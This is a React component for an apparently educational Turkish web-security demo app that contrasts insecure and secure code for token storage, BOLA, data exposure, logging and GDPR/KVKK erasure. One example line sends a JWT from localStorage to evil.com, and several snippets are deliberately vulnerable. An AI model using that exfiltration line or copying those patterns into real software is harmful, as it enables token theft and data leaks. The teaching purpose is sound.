import { useState } from "react";
import {
  Shield,
  LogOut,
  Lock,
  AlertTriangle,
  Database,
  ScrollText,
  Trash2,
  ChevronRight,
  User,
} from "lucide-react";
import { DemoSection } from "./DemoSection";
import {
  demoLocalStorageRisk,
  demoSecureCookie,
  demoBOLA,
  demoFixedAuthorization,
  demoExcessiveDataExposure,
  demoDataMinimization,
  demoUnsafeLogging,
  demoSafeLogging,
  demoDeleteUser,
} from "./demos";
import { mockUsers } from "./mockStore";
import type { DemoResult } from "./types";
import { ResultPanel } from "./ResultPanel";

interface ProfilePageProps {
  userId: number;
  username: string;
  onLogout: () => void;
}

const NAV = [
  { id: "auth", label: "Kimlik Doğrulama", icon: Lock },
  { id: "bola", label: "Yetkilendirme (BOLA)", icon: AlertTriangle },
  { id: "data", label: "Veri İfşası", icon: Database },
  { id: "logging", label: "Loglama", icon: ScrollText },
  { id: "erasure", label: "Silinme Hakkı", icon: Trash2 },
];

export function ProfilePage({ userId, username, onLogout }: ProfilePageProps) {
  const user = mockUsers.find((u) => u.id === userId)!;
  const [erasureResult, setErasureResult] = useState<DemoResult | null>(null);
  const [activeSection, setActiveSection] = useState("auth");

  const scrollTo = (id: string) => {
    setActiveSection(id);
    document.getElementById(id)?.scrollIntoView({ behavior: "smooth", block: "start" });
  };

  const roleLabel = user.role === "admin" ? "Yönetici" : "Kullanıcı";

  return (
    <div className="min-h-screen bg-background flex flex-col">
      {/* Üst çubuk */}
      <header className="sticky top-0 z-30 bg-card border-b border-border px-6 py-3 flex items-center justify-between">
        <div className="flex items-center gap-3">
          <Shield className="w-5 h-5 text-blue-500" />
          <span className="font-semibold text-foreground">Web Güvenliği Demo</span>
          <span className="hidden sm:inline text-xs bg-yellow-100 text-yellow-800 border border-yellow-300 px-2 py-0.5 rounded-full">
            Eğitim Amaçlı
          </span>
        </div>
        <div className="flex items-center gap-4">
          <div className="flex items-center gap-2 text-sm text-muted-foreground">
            <User className="w-4 h-4" />
            <span>
              {username}
              <span className="ml-1 text-xs bg-muted px-1.5 py-0.5 rounded">{roleLabel}</span>
            </span>
          </div>
          <button
            onClick={onLogout}
            className="flex items-center gap-1.5 text-sm text-muted-foreground hover:text-destructive transition-colors"
          >
            <LogOut className="w-4 h-4" />
            <span className="hidden sm:inline">Çıkış Yap</span>
          </button>
        </div>
      </header>

      <div className="flex flex-1 max-w-7xl mx-auto w-full">
        {/* Kenar çubuğu navigasyonu */}
        <aside className="hidden lg:flex flex-col w-60 shrink-0 p-4 pt-8 gap-1">
          {NAV.map(({ id, label, icon: Icon }) => (
            <button
              key={id}
              onClick={() => scrollTo(id)}
              className={`flex items-center gap-2.5 px-3 py-2 rounded-lg text-sm text-left transition-colors ${
                activeSection === id
                  ? "bg-primary text-primary-foreground"
                  : "text-muted-foreground hover:bg-accent hover:text-accent-foreground"
              }`}
            >
              <Icon className="w-4 h-4 shrink-0" />
              {label}
              {activeSection === id && <ChevronRight className="w-3 h-3 ml-auto" />}
            </button>
          ))}

          {/* Güvenlik başlıkları bilgi kutusu */}
          <div className="mt-6 p-3 bg-green-50 border border-green-200 rounded-lg">
            <p className="text-xs font-semibold text-green-800 mb-1 flex items-center gap-1">
              <Shield className="w-3 h-3" /> Helmet Aktif
            </p>
            <p className="text-xs text-green-700 leading-relaxed">
              Bu uygulama, güvenli HTTP yanıt başlıklarını otomatik olarak ayarlamak için Helmet.js kullanır:
            </p>
            <ul className="text-xs text-green-700 mt-1 space-y-0.5 font-mono">
              <li>Content-Security-Policy</li>
              <li>X-Frame-Options: DENY</li>
              <li>X-Content-Type-Options</li>
              <li>Referrer-Policy</li>
              <li>Strict-Transport-Security</li>
            </ul>
          </div>
        </aside>

        {/* Ana içerik */}
        <main className="flex-1 p-4 sm:p-6 lg:p-8 space-y-8 min-w-0">
          {/* Profil kartı */}
          <div className="bg-card border border-border rounded-xl p-6 flex items-center gap-4">
            <div className="w-14 h-14 rounded-full bg-primary/10 border border-border flex items-center justify-center shrink-0">
              <User className="w-7 h-7 text-primary" />
            </div>
            <div>
              <h1 className="text-foreground">{username}</h1>
              <p className="text-sm text-muted-foreground">{user.email}</p>
              <span className="text-xs bg-blue-100 text-blue-800 border border-blue-200 px-2 py-0.5 rounded mt-1 inline-block">
                {roleLabel}
              </span>
            </div>
            <div className="ml-auto hidden sm:block text-right text-xs text-muted-foreground">
              <p>Kullanıcı ID: #{user.id}</p>
              <p className="mt-0.5">Oturum: Aktif</p>
            </div>
          </div>

          {/* Tanıtım bandı */}
          <div className="bg-blue-50 border border-blue-200 rounded-xl p-4">
            <p className="text-sm text-blue-900">
              <strong>Nasıl kullanılır:</strong> Aşağıdaki her bölümde bir{" "}
              <span className="text-red-600 font-medium">kırmızı (güvensiz)</span> ve bir{" "}
              <span className="text-green-700 font-medium">yeşil (güvenli)</span> düğme bulunur.
              Önce kırmızı düğmeye tıklayarak saldırıyı görün, ardından yeşil düğmeye tıklayarak
              çözümü inceleyin. Uygulama farklarını görmek için{" "}
              <em>Kod Karşılaştırmasını Göster</em> seçeneğine tıklayın.
            </p>
          </div>

          {/* ── Bölüm 1: Kimlik Doğrulama ── */}
          <div id="auth">
            <DemoSection
              id="auth-inner"
              category="OWASP API2 · CWE-922"
              title="Token Depolama: LocalStorage ve HttpOnly Cookie Karşılaştırması"
              description="LocalStorage, sayfadaki tüm JavaScript'e açıktır. Uygulamanın herhangi bir yerindeki veya üçüncü taraf bir scriptteki XSS açığı tokeni çalabilir. HttpOnly çerezler JavaScript tarafından hiç okunamaz."
              vulnerableButton="LocalStorage Riskini Göster"
              secureButton="Güvenli Cookie'yi Göster"
              onVulnerable={demoLocalStorageRisk}
              onSecure={demoSecureCookie}
              codeVulnerable={`// İSTEMCİ — güvensiz\nconst token = await girisYap(bilgiler);\nlocalStorage.setItem('jwt', token);\n\n// Saldırganın XSS'i onu okur:\nfetch('https://evil.com/?t=' + localStorage.getItem('jwt'));`}
              codeSecure={`// SUNUCU — güvenli (Express + cookie-session)\nres.cookie('oturum', oturumId, {\n  httpOnly: true,    // JS göremez\n  secure: true,      // Yalnızca HTTPS\n  sameSite: 'strict',// CSRF yok\n  maxAge: 3_600_000,\n});\n\n// XSS bu çerezi okuyamaz`}
            />
          </div>

          {/* ── Bölüm 2: BOLA ── */}
          <div id="bola">
            <DemoSection
              id="bola-inner"
              category="OWASP API1 · CWE-639"
              title="Bozuk Nesne Düzeyi Yetkilendirme (BOLA)"
              description="En yaygın API güvenlik açığı. Saldırgan bir kullanıcı olarak kimlik doğrular, ardından başka bir kullanıcının verilerine erişmek için URL'deki kaynak ID'sini değiştirir. Sunucuda herhangi bir yetkilendirme kontrolü yoktur."
              vulnerableButton="BOLA Saldırısını Göster"
              secureButton="Düzeltilmiş Yetkilendirmeyi Göster"
              onVulnerable={() => demoBOLA(userId)}
              onSecure={() => demoFixedAuthorization(userId)}
              codeVulnerable={`// GÜVENSİZ — sahiplik kontrolü yok\napp.get('/api/kullanicilar/:id', auth, (req, res) => {\n  const user = db.bul(req.params.id);\n  res.json(user); // kimliği doğrulanan herhangi bir kullanıcı\n             // herhangi bir kaydı alabilir\n});`}
              codeSecure={`// GÜVENLİ — sahipliği doğrula\napp.get('/api/kullanicilar/:id', auth, (req, res) => {\n  const id = parseInt(req.params.id);\n  if (req.user.id !== id && req.user.role !== 'admin') {\n    return res.status(403).json({ hata: 'Erişim Yasak' });\n  }\n  res.json(temizle(db.bul(id)));\n});`}
            />
          </div>

          {/* ── Bölüm 3: Veri İfşası ── */}
          <div id="data">
            <DemoSection
              id="data-inner"
              category="OWASP API3 · KVKK/GDPR Madde 5(1)(c)"
              title="Aşırı Veri İfşası ve Veri Minimizasyonu"
              description="Veritabanı modelinin tamamını serileştirip istemciye göndermek TC kimlik no, maaş, kredi kartı ve şifreleri ifşa eder — arayüz bunları hiç göstermese bile. Tarayıcı Geliştirici Araçları → Ağ sekmesi her şeyi görünür kılar."
              vulnerableButton="Aşırı Veri İfşasını Göster"
              secureButton="Veri Minimizasyonunu Göster"
              onVulnerable={() => demoExcessiveDataExposure(userId)}
              onSecure={() => demoDataMinimization(userId)}
              codeVulnerable={`// GÜVENSİZ — ORM modelinin tamamını serileştirir\napp.get('/api/profil', auth, (req, res) => {\n  const user = db.bul(req.user.id);\n  res.json(user); // tc, maas, krediKarti dahil…\n});`}
              codeSecure={`// GÜVENLİ — açık alan izin listesi\nconst IZINLI = ['id', 'kullaniciAdi', 'eposta', 'rol'];\napp.get('/api/profil', auth, (req, res) => {\n  const user = db.bul(req.user.id);\n  const guvenli = Object.fromEntries(\n    IZINLI.map(k => [k, user[k]])\n  );\n  res.json(guvenli);\n});`}
            />
          </div>

          {/* ── Bölüm 4: Loglama ── */}
          <div id="logging">
            <DemoSection
              id="logging-inner"
              category="KVKK/GDPR Madde 5 · PCI-DSS Gereksinim 3"
              title="Loglarda Hassas Bilgi"
              description="Tüm istek gövdelerini veya kullanıcı nesnelerini loglamak şifreleri, tokenleri, TC kimlik numaralarını ve kredi kartı numaralarını log dosyalarına yazar. Loglar genellikle üçüncü taraflara gönderilir, yıllarca saklanır ve operasyon personelince okunabilir."
              vulnerableButton="Güvensiz Loglamayı Göster"
              secureButton="Güvenli Loglamayı Göster"
              onVulnerable={() => demoUnsafeLogging(userId)}
              onSecure={() => demoSafeLogging(userId)}
              codeVulnerable={`// GÜVENSİZ — her şeyi logluyor\napp.use((req, res, next) => {\n  logger.debug(req.body);  // şifreleri logluyor!\n  logger.debug(req.headers.authorization); // tokenleri logluyor!\n  next();\n});\nlogger.info('Kullanıcı:', JSON.stringify(user)); // KVK logluyor!`}
              codeSecure={`// GÜVENLİ — hassas alanları maskele\nconst GİZLİ = ['sifre','token','tcKimlik','krediKarti'];\nfunction gizle(obj) {\n  return Object.fromEntries(\n    Object.entries(obj).map(([k,v]) =>\n      [k, GİZLİ.includes(k) ? '[GİZLENDİ]' : v]\n    )\n  );\n}\nlogger.info('Giriş', gizle({ kullaniciAdi, id, rol, ip }));`}
            />
          </div>

          {/* ── Bölüm 5: Silinme Hakkı ── */}
          <div id="erasure" className="bg-card border border-border rounded-xl overflow-hidden">
            <div className="px-6 py-4 border-b border-border bg-muted/40">
              <span className="text-xs font-mono text-muted-foreground uppercase tracking-wider">
                KVKK Madde 7 · GDPR Madde 17
              </span>
              <h2 className="text-foreground mt-0.5">Silinme Hakkı (Unutulma Hakkı)</h2>
              <p className="text-sm text-muted-foreground mt-1">
                Veri sahipleri, tüm kişisel verilerinin silinmesini talep edebilir. Veri sorumlusu,
                saklama için yasal bir dayanak olmadıkça bunu derhal yerine getirmelidir —
                yedekler ve üçüncü taraf veri işleyiciler dahil.
              </p>
            </div>
            <div className="p-6 space-y-4">
              <div className="bg-amber-50 border border-amber-200 rounded-lg p-3 text-sm text-amber-900">
                <strong>Uyarı:</strong> Aşağıdaki düğmeye tıklamak, #{userId} numaralı kullanıcıyı (
                {username}) bellekten siler. Demo, sayfa yenilenmesinde sıfırlanır.
              </div>
              <button
                onClick={() => setErasureResult(demoDeleteUser(userId))}
                className="px-4 py-2 rounded-lg bg-destructive text-destructive-foreground hover:opacity-90 active:scale-95 transition-all text-sm flex items-center gap-2"
              >
                <Trash2 className="w-4 h-4" />
                Kullanıcıyı Sil (Silinme Hakkı)
              </button>
              <ResultPanel result={erasureResult} onClose={() => setErasureResult(null)} />
              <div className="grid md:grid-cols-2 gap-4 mt-2">
                <div>
                  <p className="text-xs font-semibold text-red-600 mb-1">Uyumsuz Uygulama</p>
                  <pre className="text-xs bg-gray-950 text-red-300 p-3 rounded-lg font-mono whitespace-pre-wrap">{`// Yalnızca yumuşak silme — veri hâlâ DB'de\nuser.silinmeTarihi = new Date();\nawait user.kaydet();\n// ✗ KVK DB'de kalıyor\n// ✗ Yedekler temizlenmiyor\n// ✗ Denetim izi yok`}</pre>
                </div>
                <div>
                  <p className="text-xs font-semibold text-green-600 mb-1">KVKK/GDPR Uyumlu</p>
                  <pre className="text-xs bg-gray-950 text-green-300 p-3 rounded-lg font-mono whitespace-pre-wrap">{`// Denetim logu ile kalıcı silme\nawait db.kullanicilar.sil({ id });\nawait isleyicileribildır(id); // GDPR Madde 19\nawait denetimLogu.kaydet({\n  islem: 'SİLİNME_HAKKI',\n  konu: id,\n  zaman: new Date(),\n  talep: 'kullanici-kendisi',\n});\n// Yedek silme zamanlandı`}</pre>
                </div>
              </div>
            </div>
          </div>

          <p className="text-center text-xs text-muted-foreground pb-8">
            Tüm veriler bellekte simüle edilmektedir. Gerçek ağ isteği yapılmamaktadır.
            Demo durumunu sıfırlamak için sayfayı yenileyin.
          </p>
        </main>
      </div>
    </div>
  );
}
